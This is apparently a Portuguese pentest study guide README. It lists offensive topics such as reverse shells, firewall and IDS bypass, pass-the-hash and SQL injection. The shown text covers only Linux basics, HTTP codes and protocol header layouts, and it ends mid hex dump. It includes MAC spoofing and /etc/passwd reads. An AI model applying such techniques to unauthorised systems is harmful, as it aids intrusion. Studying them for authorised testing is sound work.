# OBSIDIANX

<p align="center">
  <img src="https://raw.githubusercontent.com/MrSturn/ObsidianX/main/OBSIDIANX.png" alt="ObsidianX Logo" width="300">
</p>

**ObsidianX** — A cybersecurity toolkit for penetration testing, reconnaissance, network analysis and vulnerability assessment.

![Python](https://img.shields.io/badge/Python-3776AB?logo=python&logoColor=white)
![Bash](https://img.shields.io/badge/Bash-121011?logo=gnubash&logoColor=white)
![Linux](https://img.shields.io/badge/Linux-FCC624?logo=linux&logoColor=black)
![Kali Linux](https://img.shields.io/badge/Kali_Linux-557C94?logo=kalilinux&logoColor=white)
![Nmap](https://img.shields.io/badge/Nmap-214478?logo=linux&logoColor=white)
![Metasploit](https://img.shields.io/badge/Metasploit-2596CD?logo=metasploit&logoColor=white)
![Burp Suite](https://img.shields.io/badge/Burp_Suite-FF6633?logo=burpsuite&logoColor=white)
![Wireshark](https://img.shields.io/badge/Wireshark-1679A7?logo=wireshark&logoColor=white)

**Reconnaissance • Enumeration • Vulnerability Analysis**

Cybersecurity Research & Security Assessment

# Sumário de Navegação - Guia de Pentest

## Dominando o Terminal Linux
- [Comandos Básicos de Navegação e Manipulação de Arquivos](#1-comandos-básicos-de-navegação-e-manipulação-de-arquivos)
- [Manipulação de Arquivos de Texto](#2-manipulação-de-arquivos-de-texto)
- [Gerenciamento de Usuários e Permissões](#3-gerenciamento-de-usuários-e-permissões)
- [Redes e Conectividade](#4-redes-e-conectividade)
- [Localização de Arquivos](#5-localização-de-arquivos)
- [Filtros e Manipulação de Dados](#6-filtros-e-manipulação-de-dados)
- [Comandos Windows Equivalentes](#7-comandos-windows-equivalentes)

## Protocolos Web e Segurança
- [HTTP e Requisições / Códigos de Status](#protocolos-web-e-segurança)
- [Endereços e Portas](#endereços-e-portas)
- [Composição de um Protocolo de Rede](#composição-de-um-protocolo-de-rede)

## Tipos de Protocolo
- [Protocolo Ethernet](#protocolo-ethernet)
- [Protocolo ARP](#protocolo-arp)
- [Protocolo HTTP](#protocolo-http)
- [Protocolo IP](#protocolo-ip)
  - [Time To Live - TTL](#time-to-live---ttl)
  - [Entendendo o TTL Excedido](#entendendo-o-ttl-excedido)
  - [Fragmentação de Pacotes](#fragmentação-de-pacotes)
- [Protocolo TCP](#protocolo-tcp)
  - [Flags TCP](#flags-tcp)
  - [3WHS - Three-way Handshake](#3whs---three-way-handshake)
- [Protocolo UDP](#protocolo-udp)

## DNS (Conceitos Básicos)
- [A Vida sem o DNS](#a-vida-sem-o-dns)
- [A Vida com o DNS](#a-vida-com-o-dns)

## Protocolo ICMP
- [Estrutura do Protocolo ICMP](#estrutura-do-protocolo-icmp)
- [Tipos e Códigos ICMP](#tipos-e-códigos-icmp)
- [Importância do ICMP](#importância-do-icmp)

## PING
- [PING](#ping)

## Bytes na Rede
- [Analisando Bytes - Linha 1](#analisando-bytes---linha-1)
- [Calculando o Byte das Flags TCP](#calculando-o-byte-das-flags-tcp)

## Python para Pentest
- [Comandos do Sistema](#comandos-do-sistema)
- [Módulo OS](#módulo-os)
- [Módulo SYS](#módulo-sys)

## Bind Shell & Reverse Shell
- [Bind Shell](#bind-shell)
- [Reverse Shell](#reverse-shell)

## Vencendo Firewall
- [Informações](#informações)
- [Cenário 01 - Sem Firewall](#cenário-01---sem-firewall)
- [Cenário 02 - Firewall Básico](#cenário-02---firewall-básico)
- [Cenário 03 - Firewall](#cenário-03---firewall)
- [Cenário 04 - Falha nas Regras do FW](#cenário-04---falha-nas-regras-do-fw)

## NetCat vs NCat
- [NetCat](#netcat)
- [NCat](#ncat)

## Coleta de Informações
- [Ferramentas e Sites](#ferramentas--sites)
- [Informações sobre Colaboradores](#informações-sobre-colaboradores)
- [Hunter.io](#hunterio)
- [Vazamentos de Dados](#vazamentos-de-dados)
- [Pastebin](#pastebin)
- [Trello](#trello)
- [URL Crazy](#url-crazy)
- [Google Hacking](#google-hacking)
- [Bing Hacking](#bing-hacking)
- [NDN - Non-Delivery Notification](#ndn---non-delivery-notification)
- [TheHarvester](#theharvester)
- [Metadados](#metadados)
- [IANA](#iana)
  - [Netblock x ASN](#netblock-x-asn)
  - [WHOIS](#whois)
  - [WHOIS em Python](#whois-em-python)
  - [RDAP](#rdap)
  - [Pesquisa por IP](#pesquisa-por-ip)
- [BGP - Border Gateway Protocol](#bgp---border-gateway-protocol)
- [Shodan](#shodan)
- [Censys](#censys)

## DNS - Domain Name System
- [Registros](#registros)
- [Consulta de DNS](#consulta-de-dns)
- [Transferência de Zona](#transferência-de-zona)
- [Brute Force DNS](#brute-force-dns)
- [SPF - Sender Policy Framework](#spf---sender-policy-framework)
- [Subdomain Takeover](#subdomain-takeover)
- [Ferramentas DNS](#ferramentas-dns)
- [Coleta de Informações - Passiva](#coleta-de-informações---passiva)
- [Certificados Digitais](#certificados-digitais)

## Web Reconnaissance
- [Coleta de Informações - Web](#coleta-de-informações---web)
- [Web Recon](#web-recon)
- [Análise de Respostas HTTP](#análise-de-respostas-http)
- [Bypass User-Agent](#bypass-user-agent)
- [Ferramentas Adicionais](#ferramentas-adicionais)
- [Análise de Erros e Banners](#análise-de-erros-e-banners)
- [Mapear a Página](#mapear-a-página)

## Rastreamento de Rota
- [Tracking the Route](#tracking-the-route)
- [Usando PING para Tracking Route](#usando-ping-para-tracking-route)
- [Usando Traceroute](#usando-traceroute)
- [Firewall (IPTABLES)](#firewall)
- [PING SWEEP](#ping-sweep)
- [NMAP](#nmap)
- [ARP](#arp)
- [Bypass in Firewall](#bypass-in-firewall)

## IDS/IPS
- [IDS - Mecanismo de Defesa](#ids---mecanismo-de-defesa)
- [Bypass IDS/IPS/FW](#bypass-idsipsfw)
- [SCAPY](#scapy)
  - [Port Scan com Scapy](#port-scan-com-scapy)

## Enumeração de Serviços
- [Enumeração - Importância e Processo](#enumeração)
- [HTTP](#http)
- [HTTPS](#https)
- [Web Application Firewall](#web-application-firewall)
- [FTP - File Transfer Protocol](#ftp---file-transfer-protocol)
- [NetBIOS / SMB](#netbios--smb)
- [POP3 - Porta 110](#pop3---porta-110)
- [SMTP - Porta 25](#smtp---porta-25)
- [Telnet - Porta 23](#telnet---porta-23)
- [SSH - Porta 22](#ssh---porta-22)
- [NFS - Porta 2049/tcp](#nfs---porta-2049tcp)
- [SNMP - Porta 161 UDP](#snmp---porta-161-udp)
- [MySQL - Porta 3306](#mysql---porta-3306)

## Análise de Vulnerabilidades
- [Fase de Análise de Vulnerabilidades](#fase-de-análise-de-vulnerabilidades)
- [Processo](#processo)
- [Bases de Dados de Vulnerabilidades e Exploits](#bases-de-dados-de-vulnerabilidades-e-exploits)
- [Scanners de Vulnerabilidades](#scanners-de-vulnerabilidades)
- [Vantagens x Desvantagens](#vantagens-x-desvantagens)
- [NMAP NSE](#nmap-nse)
- [Metasploit Framework](#metasploit-framework)
- [Explorando Vulnerabilidades no Linux](#explorando-vulnerabilidades-no-linux)

## Hashes e Senhas
- [O que é um Hash](#o-que-é-um-hash)
- [One Way x Two Way](#one-way-x-two-way)
- [Hashes em Python](#trabalhando-com-hashes-em-python)
- [Identificando Hashes - Linux](#identificando-hashes---linux)
- [Senhas](#senhas)
- [Senhas em Sistemas Linux](#senhas-em-sistemas-linux)
- [Hashes e Senhas em Sistemas Windows](#hashes-e-senhas-em-sistemas-windows)
- [Sistemas Windows com Active Directory (AD)](#sistemas-windows---servidores-com-active-directory-ad)
- [Pass The Hash](#pass-the-hash)
- [Crackmapexec](#swiss-army-knife-para-pentest-em-redes---windows)
- [Captura de Hash e Credenciais na Rede](#captura-de-hash-e-credenciais-na-rede)

## Pentest Interno - Do Zero ao Domain Admin
- [Part 1: Recon / Identificando Escopo](#pentest-interno---do-zda---part-1-recon-identificando-escopo)
- [Part 2: Capturando Hashes via NBT-NS / LLMNR](#pentest-interno---do-zda---part-2-capturando-hashes-via-nbt-ns--llmnr)
- [Part 3: Validando as Credenciais Obtidas](#pentest-interno---do-zda---part-3-validando-as-credenciais-obtidas)
- [Part 4: Coletando Informações do Servidor AD](#pentest-interno---do-zda---part-4-coletando-informações-do-servidor-ad)
- [Part 5: Conseguindo Domain Admin](#pentest-interno---do-zda---part-5-conseguindo-domain-admin)
- [Part 6: Obtendo Acesso ao Servidor](#pentest-interno---do-zda---part-6-obtendo-acesso-ao-servidor)
- [Part 7: Obtendo Completo Acesso ao Servidor](#pentest-interno---do-zda---part-7-obtendo-completo-acesso-ao-servidor)

## Ataques de Força Bruta
- [Brute Force (conceito)](#ataque-em-senhas---brute-force)
- [Wordlist](#ataques-em-senhas---wordlist)
- [Mutação de Wordlist](#ataques-em-senhas---gerando-mutação-na-wordlist)
- [Wordlist Personalizada](#ataques-em-senhas---gerando-uma-wordlist-personalizada)
- [Key Space Brute Force](#ataques-em-senhas---key-space-brute-force)
- [Hydra](#ataques-em-senhas---hydra)
- [Reverse Brute Force](#reverse-brute-force)
- [Low-Hanging Fruit](#brute-force---low-hanging-fruit)
- [Script Python FTP](#brute-force---criando-um-script-em-python-para-ftp)
- [Script Python SSH (Part 1)](#brute-force---ssh-part-1-criando-um-script-em-python)
- [Script Python SSH (Part 2)](#brute-force---ssh-part-2-criando-um-script-em-python)
- [Script Bash](#brute-force---script-quebra-galho-em-bash)

## Assembly e Exploração
- [DEV Exploitation Assembly para Pentesters - Windows](#dev-exploitation-assembly-para-pentesters---windows)
- [Introdução Assembly no Linux](#introdução-assembly-no-linux)
- [SYSCALL](#syscall)
- [Arquiteturas, Instruções e System Calls no Linux](#arquiteturas-instruções-e-system-calls-no-linux)
- [Assembler + Linker](#assembler--linker)
- [Debuggers para Linux](#debuggers-para-linux)
- [Sintaxes Assembly](#sintaxes-assembly)
- [Organização Básica de Computadores](#organização-básica-de-computadores)
- [CPU - Central Processing Unit](#cpu---central-processing-unit)
- [Assembly](#assembly)

## Pentest Web - Web Hacking
- [Linguagem SQL](#linguagem-sql)
- [MySQL - Funções e Comandos Úteis](#mysql--funções-e-comandos-úteis)
- [Entendendo o SQL Injection (Bypass)](#entendendo-o-sql-injection-bypass)
- [SQL Injection - Error-Based](#sql-injection-sqli---error-based)
- [Gobuster / Enumeração de Diretórios e Arquivos](#11-enumeração-de-diretórios-e-arquivos-gobuster)
- [Testar Métodos HTTP](#12-testar-quais-métodos-http-o-servidor-aceita)
- [Conexão TCP Direta (Netcat)](#13-conexão-tcp-direta-netcat)
- [WebDAV](#2-webdav--conceitos-rápidos)
- [Burlando Autenticação via Métodos HTTP](#3-burlandomanipulando-autenticação-via-métodos-http)
- [Verificação e Resolução de Erros Comuns](#4-verificação-e-resolução-de-erros-comuns)
- [Prevenção e Mitigações contra SQLi](#prevenção-e-mitigações-contra-sqli-para-desenvolvedores)
- [Exemplos de Prepared Statements](#exemplos-de-prepared-statements)
- [Full Path Disclosure - FPD](#full-path-disclosure---fpd)
- [Path Traversal / Directory Traversal](#path-traversal--directory-traversal)
- [LFI - Local File Inclusion](#lfi-local-file-inclusion)
- [LOG Poisoning](#log-poisoning-infecção-de-logs)
- [RFI - Remote File Inclusion](#rfi-remote-file-inclusion)
- [HTML Injection](#2-html-injection-injeção-de-html)
- [XSS - Cross-Site Scripting](#xss-cross-site-scripting)
  - [XSS Refletido](#xss-refletido-reflected-xss)
  - [XSS Armazenado](#xss-armazenado-stored-xss)
  - [XSS Baseado em DOM](#xss-baseado-em-dom-dom-based-xss)
  - [SELFXSS](#selfxss-self-cross-site-scripting)
- [Ferramenta: XSStrike](#ferramenta-xsstrike)
- [URL Encode](#url-encode-codificação-de-url)

## Awesome One-liner Bug Bounty
- [Definições](#definitions)
- [Local File Inclusion](#local-file-inclusion)
- [Open-redirect](#open-redirect)
- [XSS](#xss-1)
- [Prototype Pollution](#prototype-pollution)
- [CVEs (CVE-2020-5902, CVE-2020-3452, CVE-2022-0378)](#cve-2020-5902)
- [vBulletin RCE](#vbulletin-562---widget_tabbedcontainer_tab_panel-remote-code-execution)
- [Find JavaScript Files / Extract Endpoints](#find-javascript-files)
- [Recon de CIDR, Org e Subdomínios (RapidDNS, BufferOver, Riddler, VirusTotal, CertSpotter, Archive, JLDC, SecurityTrails, sonar.omnisint.io, synapsint.com, crt.sh)](#get-cidr--org-information-from-target-lists)
- [Subdomain Bruteforce (DNS Over HTTPS, FFUF)](#bruteforcing-subdomain-using-dns-over)
- [Ports Scan sem CloudFlare](#ports-scan-without-cloudflare)
- [Criação de Wordlists Customizadas](#create-custom-wordlists)
- [Extração de Informações (OTX AlienVault)](#extracts-juicy-informations)
- [Subdomain Takeover](#find-subdomains-takeover)
- [ParamSpider](#dump-custom-urls-from-paramspider)
- [Probing de URLs (cURL + Parallel)](#urls-probing-with-curl--parallel)
- [Escopo de Bug Bounty (chaos-bugbounty-list, bounty-targets-data)](#dump-in-scope-assets-from-chaos-bugbounty-list)
- [Sitemap.xml](#dump-urls-from-sitemapxml)
- [Pure Bash Linkfinder](#pure-bash-linkfinder)
- [Swagger.json](#extract-endpoints-from-swaggerjson)
- [CORS Misconfiguration](#cors-misconfiguration)
- [Hidden Servers / Admin Panels](#find-hidden-servers-andor-admin-panels)
- [api.recon.dev](#recon-using-apirecondev)
- [Live Hosts/Domains/Assets](#find-live-hostdomainassets)
- [XSS sem gf](#xss-without-gf)
- [Subdomínios a partir de IPs](#get-subdomains-from-ips)
- [Content-Security-Policy](#gather-domains-from-content-security-policy)

## Recursos Adicionais
- [Links Úteis](#links-úteis)
- [Wordlists](#wordlists)
- [Ferramentas Principais](#ferramentas-principais)

# Pentest

## Dominando o Terminal Linux

### 1. Comandos Básicos de Navegação e Manipulação de Arquivos

#### Verificar Diretório Atual
```sh
pwd  
```
- Mostra o caminho absoluto do diretório atual.

```sh
pwd --help  
```
- Exibe a ajuda sobre o comando `pwd`.  

```sh
man pwd  
```
- Abre o manual do comando `pwd`, explicando seu funcionamento.

#### Listar Arquivos e Diretórios
```sh
ls  
```
- Lista arquivos e diretórios no local atual.

```sh
ls -l  
```
- Lista detalhadamente (permissões, dono, grupo, tamanho, data de modificação).

```sh
ls -la
```
- Mostra todos os arquivos, inclusive ocultos.

#### Criar e Remover Arquivos/Pastas
```sh
mkdir nome_da_pasta  
```
- Cria um diretório.

```sh
mkdir .nome_da_pasta  
```
- Cria um diretório oculto.

```sh
rmdir nome_da_pasta  
```
- Remove um diretório vazio.

```sh
rm nome_do_arquivo  
```
- Remove um arquivo.

```sh
rm -rf nome_da_pasta  
```
- Remove um diretório e todos os seus arquivos.

```sh
touch nome_do_arquivo  
```
- Cria um arquivo vazio.

```sh
> nome_do_arquivo  
```
- Também cria um arquivo vazio.

#### Copiar e Mover Arquivos
```sh
cp origem destino  
```
- Copia um arquivo para outro local.

```sh
cp -r origem destino  
```
- Copia diretórios de forma recursiva.

```sh
mv origem destino  
```
- Move ou renomeia arquivos/diretórios.

### 2. Manipulação de Arquivos de Texto

#### Escrever e Ler Arquivos
```sh
echo "Texto"  
```
- Exibe a string "Texto" no terminal.

```sh
echo "Texto" > arquivo.txt  
```
- Escreve "Texto" dentro do arquivo, sobrescrevendo o conteúdo anterior.

```sh
echo "Outro texto" >> arquivo.txt  
```
- Adiciona "Outro texto" ao final do arquivo.

```sh
cat arquivo.txt  
```
- Exibe o conteúdo do arquivo.

```sh
tac arquivo.txt  
```
- Exibe o conteúdo do arquivo de trás para frente.

#### Exibir Linhas Específicas
```sh
head arquivo.txt  
```
- Mostra as primeiras 10 linhas do arquivo.

```sh
head -n 5 arquivo.txt  
```
- Mostra as primeiras 5 linhas do arquivo.

```sh
tail arquivo.txt  
```
- Mostra as últimas 10 linhas do arquivo.

```sh
tail -f arquivo.log  
```
- Exibe o arquivo em tempo real (útil para logs).

### 3. Gerenciamento de Usuários e Permissões

#### Identificar Tipo de Usuário
- Se o prompt inicia com `#`, é um usuário **root**.
- Se inicia com `$`, é um usuário **comum**.

#### Adicionar e Remover Usuários
```sh
adduser nome  
```
- Adiciona um novo usuário.

```sh
deluser nome  
```
- Remove um usuário.

```sh
useradd -d /home/usuario -s /bin/bash usuario  
```
- Cria um usuário sem pedir senha.

```sh
passwd usuario  
```
- Define uma senha para o usuário.

#### Trocar de Usuário
```sh
su usuario  
```
- Muda para o usuário especificado.

#### Gerenciar Privilégios
```sh
visudo  
```
- Edita o arquivo de permissões do sudo (`/etc/sudoers`).

### 4. Redes e Conectividade

```sh
ifconfig  
```
- Mostra detalhes da interface de rede.

```sh
ifconfig eth0 10.1.1.23 netmask 255.255.255.0  
```
- Define um IP manualmente.

```sh
netstat -nlpt  
```
- Exibe conexões ativas e serviços rodando.

```sh
service nome_do_serviço start  
```
- Inicia um serviço no sistema.

#### Manipulação de Endereços MAC
```sh
macchanger -r eth0
```
- Altera o endereço MAC aleatoriamente.

```sh
macchanger -p eth0
```
- Restaura o endereço MAC original.

```sh
macchanger -m
```
- Mostra informações sobre o endereço MAC.

### 5. Localização de Arquivos

```sh
locate arquivo  
```
- Encontra rapidamente um arquivo pelo nome.

```sh
whereis nome  
```
- Mostra onde o binário, manual e código-fonte estão localizados.

```sh
which nome  
```
- Indica o caminho do executável de um programa.

```sh
find /caminho -name "arquivo"  
```
- Busca arquivos e diretórios de forma avançada.

### 6. Filtros e Manipulação de Dados

#### Uso do grep
```sh
grep "palavra" arquivo.txt  
```
- Busca linhas que contenham "palavra".

#### Uso do awk e cut
```sh
awk -F: '{print $1}' /etc/passwd  
```
- Exibe apenas a primeira coluna do arquivo `/etc/passwd`.

```sh
cut -d: -f1 /etc/passwd  
```
- Mesmo resultado do `awk`, mas usando `cut`.

### 7. Comandos Windows Equivalentes

| Linux | Windows |
|------------------|------------------|
| `ifconfig` | `ipconfig` |
| `netstat -nlpt` | `netstat -n` |
| `ps aux` | `tasklist` |
| `kill PID` | `taskkill /PID número` |
| `adduser` | `net user nome /add` |
| `deluser` | `net user nome /delete` |

## Protocolos Web e Segurança

### HTTP e Requisições
- Cliente (Chrome, Firefox, Curl) faz **requisição HTTP**.
- Servidor (Apache, Nginx) envia **resposta HTTP**.

### Códigos de Status HTTP

| Código | Nome                         | Descrição                                                                 |
|--------|------------------------------|---------------------------------------------------------------------------|
| 100    | Continue                     | O servidor recebeu os headers e o cliente pode prosseguir com o corpo.   |
| 101    | Switching Protocols          | O servidor está mudando de protocolo conforme solicitado.                |
| 200    | OK                           | Requisição bem-sucedida.                                                 |
| 201    | Created                      | Recurso criado com sucesso.                                              |
| 202    | Accepted                     | Requisição aceita para processamento, mas ainda não concluída.           |
| 204    | No Content                   | Requisição bem-sucedida, mas sem corpo de resposta.                      |
| 301    | Moved Permanently            | O recurso foi movido de forma permanente para outra URL.                 |
| 302    | Found (Moved Temporarily)    | O recurso foi movido temporariamente.                                    |
| 304    | Not Modified                 | Conteúdo não foi modificado desde a última requisição.                   |
| 307    | Temporary Redirect           | Redirecionamento temporário (método HTTP não muda).                      |
| 308    | Permanent Redirect           | Redirecionamento permanente (método HTTP não muda).                      |
| 400    | Bad Request                  | Requisição inválida ou malformada.                                       |
| 401    | Unauthorized                 | Requisição requer autenticação.                                          |
| 403    | Forbidden                    | Acesso negado.                                                           |
| 404    | Not Found                    | Recurso não encontrado.                                                  |
| 405    | Method Not Allowed           | Método HTTP não permitido para o recurso.                                |
| 408    | Request Timeout              | Tempo de requisição excedido.                                            |
| 409    | Conflict                     | Conflito com o estado atual do recurso.                                  |
| 410    | Gone                         | Recurso não está mais disponível.                                        |
| 429    | Too Many Requests            | Limite de requisições excedido.                                          |
| 500    | Internal Server Error        | Erro genérico no servidor.                                               |
| 501    | Not Implemented              | O servidor não reconhece ou não pode processar o método da requisição.   |
| 502    | Bad Gateway                  | O servidor recebeu uma resposta inválida do servidor upstream.           |
| 503    | Service Unavailable          | O servidor está indisponível no momento.                                 |
| 504    | Gateway Timeout              | O servidor upstream não respondeu a tempo.                               |

### Endereços e Portas
- **Endereço físico (MAC Address)**: 6 bytes, primeiros 3 identificam o fabricante.
- **Endereço lógico (IP Address)**: 4 octetos definindo rede e host.
- **Portas**: Cada serviço usa uma porta única (ex: SSH na 22, HTTP na 80).
- **Socket**: Representação IP:PORTA (ex: `192.168.0.200:8080`).

### Composição de um Protocolo de Rede
A maioria dos protocolos de rede são compostos por um cabeçalho e uma área de dados:

- **Header**: Cada header tem uma estrutura específica.
- **Payload**: Contém as informações que o protocolo carrega.

#### Exemplo de Encapsulamento
Um frame ethernet contém um pacote IP que contém um segmento TCP que contém os dados com o protocolo HTTP.

# Tipos de Protocolo

## Protocolo Ethernet

### Estrutura do Protocolo Ethernet

| MAC de Destino | MAC de Origem | Tipo | Payload | Checksum |
|----------------|---------------|------|---------|----------|

- **MAC de Destino**: Contém o endereço físico da placa de rede de destino.
- **MAC de Origem**: Contém o endereço físico da placa de rede de origem.
- **Tipo**: Código que identifica o tipo de protocolo (0800 = IP / 0806 = ARP).
- **Payload**: Contém os dados a serem transportados (outros protocolos). O tamanho máximo do payload ethernet é de 1500 bytes.

## Protocolo ARP

O ARP tem a habilidade de descobrir qual endereço MAC está associado a um determinado endereço IP. Para fazer isso, o ARP utiliza os formatos **ARP Request** e **ARP Reply**:

- **ARP Request**: Pergunta quem tem um determinado IP e qual o seu endereço MAC.
- **ARP Reply**: É uma resposta enviada pelo host que tem o IP requisitado. Ao responder o **ARP Request**, o host envia seu endereço MAC.
- O host que recebe a resposta armazena o IP e MAC por um tempo.

### Estrutura do Protocolo ARP

```
|---------------------------------|-----------------------------------------------|
| Hardware Type                   | Protocol Type                                 |
|-------------------------------------------------------------------------------|
| HW addr length | Prot addr length | Operation (0x0001=Request, 0x0002=Reply)  |
|-------------------------------------------------------------------------------|
|                 Sender hardware address (MAC de origem)                       |
|-------------------------------------------------------------------------------|
| Sender hardware address (MAC)   | Sender protocol address (IP)                 |
|-------------------------------------------------------------------------------|
| Sender protocol address (IP)    | Target hardware address (MAC)                |
|-------------------------------------------------------------------------------|
|                  Target hardware address (MAC)                                |
|-------------------------------------------------------------------------------|
|                  Target protocol address (IP)                                 |
|-------------------------------------------------------------------------------|
```

- A estrutura do ARP tem 4 bytes de largura.
- MAC = 6 bytes
- IP = 4 bytes

## Protocolo HTTP

O protocolo HTTP funciona através de trocas de requisições entre cliente e servidor:
- Cliente (Browser) e Servidor (Web Server)

### Estrutura do Protocolo HTTP

A estrutura do HTTP é composta de um Header e um Body. O protocolo HTTP suporta vários métodos tais como GET, POST, HEAD, PUT, DELETE, OPTIONS. Os mais utilizados são o método GET para requisitar recursos e o método POST para enviar dados, por exemplo, em formulários.

## Protocolo IP

O protocolo IP é responsável por realizar a entrega de pacotes entre máquinas. Ele não é confiável, ele apenas entrega o pacote sem realizar nenhum tipo de verificação após a entrega. Se quisermos confiabilidade, podemos associar o protocolo IP ao TCP e se quisermos velocidade, podemos associar o protocolo IP ao UDP:

- **IP + TCP** = Confiabilidade
- **IP + UDP** = Velocidade

### Estrutura do Protocolo IP

```
+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+
| Version  |  IHL  |   Type of Service   |    Total Length  |
+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+
| Identification             | Flags |  Fragment Offset     |
+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+
| Time to Live  |  Protocol  |       Header Checksum        |
+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+
|                       Source Address                      |
+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+
|                     Destination Address                   |
+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+
|                Options                    |       Padding |
+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+
```

### Time To Live - TTL

TTL ou tempo de vida do pacote IP serve justamente para que o pacote não fique vagando eternamente pela rede.

Cada vez que o pacote IP passa por um roteador (hop), o seu TTL é decrementado (-1) até se tornar 0. Quando o valor se torna 0, o roteador descarta o pacote.

O TTL é um campo do protocolo IP e cada sistema operacional implementa um valor padrão para esse campo:

- O Windows usa o TTL padrão de 128
- O Linux usa o TTL padrão de 64
- O Unix usa o TTL padrão de 255

De qualquer forma, esses valores podem ser alterados pelo usuário.

### Entendendo o TTL Excedido

Quando o TTL se torna 0, normalmente o roteador utiliza o protocolo ICMP para avisar, então ele utiliza o ICMP de tipo 11 e código 0. Sendo assim, podemos manipular o TTL a fim de descobrir o caminho e a rota que o pacote percorre.

### Fragmentação de Pacotes

Um frame ethernet aceita por padrão no máximo 1500 bytes. Sendo assim, se o pacote IP tiver mais de 1500 bytes, ele deverá ser dividido em diversos pedaços, processo que chamamos de fragmentação de pacotes.

**Exemplo**: O host cliente envia um ping para o host servidor com um pacote com 4000 bytes de tamanho:

```sh
ping -c 1 -s 4000 192.168.0.200
```

## Protocolo TCP

O protocolo TCP é um protocolo confiável para transmissão de dados, pois ele garante a entrega das informações. O TCP é orientado a conexão. Isso significa que ele só transmite se garantir que uma conexão foi estabelecida com sucesso (Three-way Handshake). O segmento TCP se comunica com portas.

### Estrutura do Protocolo TCP

```
+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+
|         Source Port       |       Destination Port        |
+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+
|                     Sequence Number                       |
+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+
|                   Acknowledgment Number                   |
+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+
|  Data |                   |U|A|P|R|S|F|                   |
| Offset|      Reserved     |R|C|S|S|Y|I|     Window        |
|       |                   |G|K|H|T|N|N|                   |
+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+
|         Checksum          | Urgent Pointer                |
+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+
|                Options                    |    Padding    |
+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+
```

### Flags TCP

Cada flag TCP tem sua função:

- **SYN**: Indica sincronizar, ou melhor, iniciar uma conexão entre os lados envolvidos
- **FIN**: Indica finalizar, ou seja, a conexão deve ser fechada
- **RST**: Indica resetar, ou melhor, quando a comunicação não é entendida ou ocorreu algum erro
- **PSH**: Indica que existem dados no payload TCP
- **ACK**: Faz a confirmação indicando que sabe qual será o próximo número de sequência
- **URG**: Indica urgente, ou seja, o conteúdo deve ser priorizado

### 3WHS - Three-way Handshake

O TCP é orientado a conexão, isso significa que ele só transmite se garantir que uma conexão foi estabelecida com sucesso. O estabelecimento dessa conexão inicial recebe o nome de **Three-way Handshake**.

## Protocolo UDP

O protocolo UDP, assim como o TCP, é um protocolo de transporte de dados. No entanto, ele não é confiável, pois NÃO garante a entrega dos dados. O protocolo UDP não é orientado a conexão, ou seja, não é necessário estabelecer uma conexão antes de começar a transmitir. Sendo assim, ele é um protocolo de entrega muito mais rápida e amplamente usado em streaming de vídeo, áudio e comunicações onde o foco é a velocidade.

### Estrutura do Protocolo UDP

```
+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+
|         Source         |        Destination       |
|          Port          |           Port           | 
+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+
|         Length         |       Checksum           |
+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+
```

# DNS

## A Vida sem o DNS
Antes do DNS existir, para acessar algum site na internet teríamos que saber o endereço IP.

## A Vida com o DNS
O DNS basicamente faz a tradução de nome para endereço IP.

### Exemplo
Cliente => Roteador => Internet => Website (servidor)

# Protocolo ICMP

## Estrutura do Protocolo ICMP

```
+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+
|         Type     |    Code      |        Checksum         |
+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+
```

## Tipos e Códigos ICMP

Existem vários tipos e códigos, mas vamos nos concentrar nos principais:

### Tipo
- 0: echo reply
- 8: echo request
- 11: time exceeded
- 3: destination unreachable

### Código
- 0: ping echo reply / ping echo request / TTL exceeded
- 0: network unreachable
- 1: host unreachable
- 2: protocol unreachable
- 3: port unreachable
- 4: fragmentation needed

### Significado
- Resposta do ping
- Envio do ping
- O TTL foi excedido (zerou)
- Rede não encontrada
- Host não encontrado
- Protocolo não encontrado
- Porta não encontrada
- O pacote precisa ser fragmentado

## Importância do ICMP

No exemplo abaixo temos o host cliente utilizando o protocolo UDP tentando se comunicar com uma porta fechada no host servidor. Lembrando que o protocolo UDP não possui nenhum tipo de controle, dessa forma o protocolo UDP sozinho não tem capacidade de avisar sobre o que acontece na comunicação.

# PING

O ping normalmente é utilizado para verificar a comunicação de rede entre hosts. A resposta permite saber se a comunicação está ocorrendo, medir tempo de resposta e detectar problemas de conexão.

# Bytes na Rede

Nós vimos frames, pacotes, segmentos e payloads, mas isso é o que nós enxergamos. Isso tudo é formado por bytes trafegando na rede:

```
|-----------------------------------------------|
d4 ab eb 4a c3 6f 66 4d 8e 9c b8 33 3a 8f 7d 2f  
